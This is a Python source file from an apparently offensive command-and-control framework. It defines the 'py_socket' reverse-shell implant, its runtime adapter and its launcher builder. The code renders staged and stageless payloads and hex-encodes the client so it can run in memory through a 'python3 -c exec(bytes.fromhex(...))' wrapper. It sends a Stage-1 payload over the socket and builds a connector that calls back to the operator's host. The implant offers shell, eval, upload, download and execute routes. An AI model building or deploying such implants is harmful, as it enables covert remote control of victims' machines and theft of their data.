"""Python client implant extension, runtime adapter, and asset processor."""

import json
from collections.abc import Mapping
from pathlib import Path
from types import MappingProxyType
from typing import Final

from declusor import config, contract, core, util

from .connection import PySocketConnection
from .renderer import PySocketRenderer

_DEFAULT_ROOT = Path(__file__).resolve().parents[2]
_CLIENT_FILENAME: Final[str] = "py_socket_client.py"
_STAGER_FILENAME: Final[str] = "py_socket_stager.py"
_CONNECTOR_PLACEHOLDER: Final[str] = '"$DECLUSOR_TRANSPORT_CONNECTOR"'


class PySocketConfig(contract.ParsedArguments, total=False):
    """Client-specific configuration options for py_socket."""


class PySocketImplant(contract.IImplantExtension[PySocketConfig]):
    """Implant that configures the Python reverse-shell client.

    Registers the ``py_socket`` implant, which deploys a self-contained Python
    agent compatible with any Python 3.6+ environment. Transport connectivity
    is injected dynamically via the active ``ITransportRuntime`` connector.
    """

    name = "py_socket"
    """Unique implant identifier."""

    description = "Cross-platform Python reverse-shell implant with in-memory execution and subprocess fallback."
    """Human-readable implant description."""

    version = "1.0.0"
    """SemVer version string."""

    author = "Declusor Team"
    """Author identifier."""

    target_runtime = config.TargetRuntime.PYTHON.value
    """Target runtime environment identifier for M x N transport composition."""

    options_type = PySocketConfig
    """Parsed options schema type."""

    routes = MappingProxyType(
        {
            config.OfficialRoute.LOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.LOAD.value],
            config.OfficialRoute.COMMAND.value: core.OFFICIAL_ROUTES[config.OfficialRoute.COMMAND.value],
            config.OfficialRoute.EVAL.value: core.OFFICIAL_ROUTES[config.OfficialRoute.EVAL.value],
            config.OfficialRoute.SHELL.value: core.OFFICIAL_ROUTES[config.OfficialRoute.SHELL.value],
            config.OfficialRoute.UPLOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.UPLOAD.value],
            config.OfficialRoute.DOWNLOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.DOWNLOAD.value],
            config.OfficialRoute.EXECUTE.value: core.OFFICIAL_ROUTES[config.OfficialRoute.EXECUTE.value],
            config.OfficialRoute.INFO.value: core.OFFICIAL_ROUTES[config.OfficialRoute.INFO.value],
        }
    )
    """Immutable supported route table mappings."""

    supported_launcher_kinds: frozenset[config.LauncherKind] = frozenset(
        {
            config.LauncherKind.STAGED,
            config.LauncherKind.STAGELESS,
        }
    )
    """Set of supported launcher delivery kinds."""

    requires_binary_stream: bool = True
    """Binary TLV framing requires a binary-safe wire transport."""

    @classmethod
    def configure_parser(cls, parser: contract.IArgumentParser, /) -> None:
        """Register py_socket-specific command-line arguments."""

        return None

    @classmethod
    def extract_options(cls, raw: Mapping[str, object], /) -> PySocketConfig:
        """Extract and construct typed options for py_socket."""

        return PySocketConfig()

    @classmethod
    def build_config(
        cls,
        host: str,
        port: int,
        options: PySocketConfig,
        /,
        filesystem: contract.ImplantFilesystem | None = None,
        mode: config.ExecutionMode = config.DEFAULT_EXECUTION_MODE,
    ) -> contract.ImplantConfig[PySocketConfig]:
        """Build the py_socket client configuration."""

        resolved_filesystem = filesystem or contract.ImplantFilesystem.from_root(_DEFAULT_ROOT)

        return contract.ImplantConfig(
            kind=cls.name,
            host=host,
            port=port,
            options=options,
            options_type=cls.options_type,
            filesystem=resolved_filesystem,
            mode=mode,
        )

    @classmethod
    def validate(cls, implant_config: contract.ImplantConfig[PySocketConfig], /) -> None:
        """Validate the py_socket client configuration."""

        core.validate_implant_launchers(
            implant_config,
            client_filename=_CLIENT_FILENAME,
            stager_filename=_STAGER_FILENAME,
        )

    @classmethod
    def build_runtime(
        cls,
        implant_config: contract.ImplantConfig[PySocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> contract.IImplantRuntime:
        """Build the py_socket runtime from implant configuration and transport connector."""

        return PySocketRuntime(implant_config, client_connector=client_connector)


class PySocketRuntime(contract.IImplantRuntime):
    """Runtime adapter between Python implant configuration and accepted transports."""

    DEFAULT_WRAPPER_TEMPLATE: Final[str] = "python3 -c 'exec(bytes.fromhex(\"$DECLUSOR_SCRIPT\"))'"
    """Default shell invocation template for monolithic stageless launcher."""

    STAGED_WRAPPER_TEMPLATE: Final[str] = "python3 -c '$DECLUSOR_SCRIPT'"
    """Shell invocation template for lightweight staged loader."""

    def __init__(
        self,
        implant_config: contract.ImplantConfig[PySocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> None:
        """Initialize Python implant runtime with active configuration, renderer, and processor.

        Raises:
            TypeError: If ``implant_config`` is ``None``.
        """

        if implant_config is None:
            raise TypeError("PySocketRuntime: 'implant_config' cannot be None.")

        self._implant_config = implant_config
        self._client_connector = client_connector
        self._renderer = PySocketRenderer()
        self._expected_ack = util.hash_sha256(config.DEFAULT_CLIENT_ACK_SEED)
        self._processor = PySocketProcessor(implant_config.filesystem)

    @property
    def processor(self) -> contract.IImplantProcessor:
        """The Python implant file store."""

        return self._processor

    @property
    def launcher(self) -> contract.LauncherDelivery:
        """Return the rendered Python client launcher delivery envelope."""

        kind = self._implant_config.launcher_kind
        rendered_bytes = self._processor.render_launcher(
            self._implant_config.host,
            self._implant_config.port,
            acknowledge=self._expected_ack,
            kind=kind,
            client_connector=self._client_connector,
        )

        wrapper = self.STAGED_WRAPPER_TEMPLATE if kind is config.LauncherKind.STAGED else self.DEFAULT_WRAPPER_TEMPLATE

        return contract.LauncherDelivery(
            script=rendered_bytes,
            wrapper_template=wrapper,
            kind=kind,
        )

    def bootstrap_stage1(self, raw_transport: contract.ITransport, /) -> None:
        """Transmit the Stage-1 Python client (with connector) over the raw transport."""

        if self._implant_config.launcher_kind is not config.LauncherKind.STAGED:
            return

        stageless_bytes = self._processor.render_launcher(
            self._implant_config.host,
            self._implant_config.port,
            acknowledge=self._expected_ack,
            kind=config.LauncherKind.STAGELESS,
            client_connector=self._client_connector,
        )
        stage1_payload = util.decode_hex_bytes(stageless_bytes)

        try:
            framed = util.pack_length_prefixed(stage1_payload, max_size=config.MAX_TLV_FRAME_SIZE)
        except ValueError as error:
            raise config.ConnectionHandshakeError(str(error), expected_ack=self._expected_ack) from error

        raw_transport.write(framed)

    def create_connection(self, transport: contract.ITransport, /) -> contract.IConnection:
        """Create a py_socket connection for an accepted transport channel."""

        timeout = self._implant_config.timeout if self._implant_config.timeout is not None else config.DEFAULT_CONNECTION_TIMEOUT

        return PySocketConnection(
            transport,
            self._renderer,
            self._processor,
            expected_ack=self._expected_ack,
            timeout=timeout,
        )


class PySocketProcessor(core.AssetProcessor):
    """Filesystem adapter for Python implant templates, libraries and payloads."""

    def __init__(
        self,
        filesystem: contract.ImplantFilesystem,
        library_extensions: tuple[str, ...] = (".py",),
        module_extensions: tuple[str, ...] = (".py",),
    ) -> None:
        """Initialize asset processor with filesystem paths and permitted extensions."""

        super().__init__(
            filesystem,
            library_extensions=library_extensions,
            module_extensions=module_extensions,
            library_separator=b"\n\n",
        )

    def render_launcher(
        self,
        host: str,
        port: int,
        /,
        *,
        acknowledge: bytes = b"",
        kind: config.LauncherKind = config.LauncherKind.STAGELESS,
        client_connector: str = "",
    ) -> bytes:
        """Read, interpolate, sanitize, and return client launcher script."""

        validated_host = util.validate_host(host, label="Host")
        validated_port = util.validate_port(port, label="Port")

        if kind is config.LauncherKind.STAGED:
            return self._render_staged_launcher(validated_host, validated_port)

        connector = client_connector.strip() if client_connector else _build_default_python_connector(validated_host, validated_port)

        return self._render_stageless_launcher(
            validated_host,
            validated_port,
            acknowledge=acknowledge,
            connector_code=connector,
        )

    def _render_staged_launcher(self, host: str, port: int) -> bytes:
        """Render the lightweight Stage-0 Python stager script."""

        stager_path = self._filesystem.launchers / _STAGER_FILENAME

        try:
            stager_template = self.load_launcher_text(_STAGER_FILENAME)
        except config.StorageValidationError as error:
            raise config.LauncherDeliveryError(f"Failed to read stager script: {error}", output_path=stager_path) from error

        # Substitute inner Python string literal safely without introducing single quotes.
        escaped_host = json.dumps(host)[1:-1]
        rendered = util.format_template(
            stager_template,
            DECLUSOR_HOST=escaped_host,
            DECLUSOR_PORT=str(port),
        )

        return rendered.strip().encode("utf-8")

    def _render_stageless_launcher(
        self,
        host: str,
        port: int,
        *,
        acknowledge: bytes,
        connector_code: str,
    ) -> bytes:
        """Render, sanitize, and hex-encode the monolithic Python client script."""

        launcher_path = self._filesystem.launchers / _CLIENT_FILENAME

        try:
            client_script_template = self.load_launcher_text(_CLIENT_FILENAME)
        except config.StorageValidationError as error:
            raise config.LauncherDeliveryError(f"Failed to read client script: {error}", output_path=launcher_path) from error

        # Interpolate launcher placeholders first so '$' tokens inside connector_code stay untouched.
        rendered = util.format_template(
            client_script_template,
            DECLUSOR_HOST=host,
            DECLUSOR_PORT=str(port),
            DECLUSOR_ACK=acknowledge.hex(),
            DECLUSOR_CH_EXIT=str(int(config.ChannelType.PROCESS_EXIT)),
            DECLUSOR_CH_STDOUT=str(int(config.ChannelType.STDOUT)),
            DECLUSOR_CH_HEARTBEAT=str(int(config.ChannelType.HEARTBEAT)),
            DECLUSOR_MAX_TLV_FRAME_SIZE=str(config.MAX_TLV_FRAME_SIZE),
        )
        with_connector = rendered.replace(_CONNECTOR_PLACEHOLDER, connector_code)

        sanitized = util.lang.python.sanitize_source(with_connector)

        return sanitized.encode("utf-8").hex().encode("ascii")


def _build_default_python_connector(host: str, port: int, /) -> str:
    """Build a plain-TCP Python 3.6+ fallback connector matching the transport contract."""

    host_literal = json.dumps(host)

    return (
        "import socket\n"
        "def _re(s, n):\n"
        "    b = bytearray()\n"
        "    while len(b) < n:\n"
        "        c = s.recv(n - len(b))\n"
        "        if not c:\n"
        "            return None\n"
        "        b.extend(c)\n"
        "    return bytes(b)\n"
        "class _TcpChannel:\n"
        "    def __init__(self, s):\n"
        "        self._s = s\n"
        "    def read_exact(self, n):\n"
        "        return _re(self._s, n)\n"
        "    def write(self, d):\n"
        "        if d:\n"
        "            self._s.sendall(d)\n"
        "    def close(self):\n"
        "        try:\n"
        "            self._s.close()\n"
        "        except OSError:\n"
        "            pass\n"
        "def _connect(sock=None):\n"
        f"    s = sock if sock is not None else socket.create_connection(({host_literal}, {port}))\n"
        "    return _TcpChannel(s)"
    )
